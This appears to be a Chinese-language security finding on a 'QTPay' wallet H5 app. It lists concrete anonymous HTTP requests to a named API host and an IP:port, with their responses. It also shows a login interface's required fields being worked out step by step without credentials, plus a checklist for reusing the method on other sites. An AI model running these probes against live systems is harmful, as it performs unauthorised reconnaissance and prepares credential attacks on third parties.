# QTPay 钱包 H5（antpay-h5）未授权业务接口 + 登录 handler 匿名可达

## 0. 背景与性质
- 目标为资金盘配套的「QTPay 钱包」H5（前端代号 antpay-h5），后端返回统一信封 `{"result":<int>,"msg":"...","data":{...}}`。
- 鉴权方式：前端 axios 拦截器统一注入 `access-token`，并固定发送 `headers["terminal"] = 3`。
- 实测结论：**鉴权是按路径白名单实现的**，运营/渠道类接口在白名单内，`/member/*` 资金态接口不在。
  - 因此本条的成立判据必须包含「阴性对照」——只看到几个 200 不能说明是"未授权放行"，也可能是"全局无鉴权"，两者后续打法完全不同。

## 1. 先定位真实 API 主机（不要靠猜域名）
H5 前端主 bundle 里能直接读到：

```js
defaults.baseURL = "https://qtgames.qtjagduiasbcsja.com";
defaults.headers["terminal"] = 3;
// 请求拦截器：config.headers["access-token"] = <token>
```

所以所有探测都要带：

```
Host: qtgames.qtjagduiasbcsja.com
terminal: 3
User-Agent: Mozilla/5.0
```

> 随机长域名（qtgames.qtjagduiasbcsja.com）是该生态的 API 主机命名特征；同一套 H5 换站点时只要重新抓 bundle 里的 baseURL 即可。

## 2. 匿名可读的业务接口（无需 access-token）

### 2.1 运营配置
```http
GET /public/getConfig HTTP/1.1
Host: qtgames.qtjagduiasbcsja.com
terminal: 3
User-Agent: Mozilla/5.0
```
```json
200 {"result":200000,"msg":"成功","data":{"list":{"is_human_face":"1","title":"QTG",
     "buy_pic":"https://<CDN>/...","sell_pic":"https://<CDN>/..."}}}
```
判据：`result == 200000` 且 `data.list` 里出现 title / 买卖币图片等运营字段。

### 2.2 运营 banner 列表
```http
GET /index/banner HTTP/1.1
Host: qtgames.qtjagduiasbcsja.com
terminal: 3
```
```json
200 {"result":200000,"data":{"list":[{"id":41,"title":"<运营活动名>","pic":"https://<CDN>/..."}]}}
```
实测响应体约 1885B。

### 2.3 渠道接口
```http
GET /apiV1/getChannel HTTP/1.1
Host: qtgames.qtjagduiasbcsja.com
terminal: 3
```
```json
200 {"result":101132,"msg":"该链接已失效"}
```
注意：返回"链接已失效"是**业务层的参数缺失/过期**，不是鉴权拒绝；说明路由存在且已过中间件。

## 3. 登录 handler 匿名可达（契约可逐维还原）
```http
POST /login/loginV2 HTTP/1.1
Host: qtgames.qtjagduiasbcsja.com
terminal: 3
Content-Type: application/json

{}
```
```json
200 {"result":1002,"msg":"账号格式错误","data":{}}
```
判据：空 body 返回"账号格式错误"而不是"无效 token / 未登录"，即登录 handler 本身未挂鉴权，且能通过报错文案反推字段。

## 4. 阴性对照（必做，排除全局放行误判）
```http
GET /member/userAmount HTTP/1.1
Host: qtgames.qtjagduiasbcsja.com
terminal: 3
```
```json
200 {"result":100001,"msg":"无效token,请重新登陆"}
```
结论：`/member/*`（余额、资金态）确实校验 access-token。**这条负例是本漏洞定性的关键**：前 4 项是"各自放行"，不是"整站无鉴权"。

## 5. 同生态收银台宿主：登录 handler 匿名可达 + 字段级递进
```http
POST /api/login HTTP/1.1
Host: 8.217.222.28:13915
terminal: 3
Content-Type: application/json

{}
```
```json
200 {"result":100001,"msg":"渠道不能为空"}
```
逐维推进（全程无 token / 无 cookie）：

| body | 回显 |
|---|---|
| `{}` | 渠道不能为空 |
| `{"channel":1}` | 用户名不能为空 |
| `{"channel":1,"username":"x"}` | 第三方账号不能为空 |

意义：匿名状态下即可把收银台登录接口的必填字段与校验顺序完整还原，后续构造凭据侧请求时不会因字段缺失浪费尝试次数 / 触发风控。

## 6. 自检清单（复用到别的站点时照着过）
1. 从前端 bundle 取 baseURL + terminal，不猜域名。
2. 每个"命中"请求都必须带 UA + terminal，否则可能是网关层 404/400。
3. 每个"未授权"结论都必须配一条 `/member/*` 类资金态接口的阴性对照。
4. 只记录"匿名可读 + 契约还原"，不要把字段校验回显写成越权/可拿资金。
5. 本机挂代理时必须 `curl --noproxy '*'`，否则代理页的 200 会造成假命中。

## 7. 常见失败原因
- 漏 `terminal: 3` → 路由匹配不到，表现为 404 或空 data。
- 域名用了 H5 页面宿主的域名（不是 baseURL 里的 API 主机）→ 落 CDN，返回 HTML 而非 JSON。
- 把 `{"result":101132,"msg":"该链接已失效"}` 当成鉴权拒绝 → 误判该路径不可用。
- 没有阴性对照 → 把"整站无鉴权"和"路径白名单放行"混为一谈，后续打法选错。

## 8. 边界
影响限于运营配置/活动信息的匿名暴露，以及登录/渠道接口的攻击面收敛不足；实测未取得任何会话、token 或资金数据。要往资金侧走，仍需解决 `/member/*` 的 access-token 获取问题（本条不涉及）。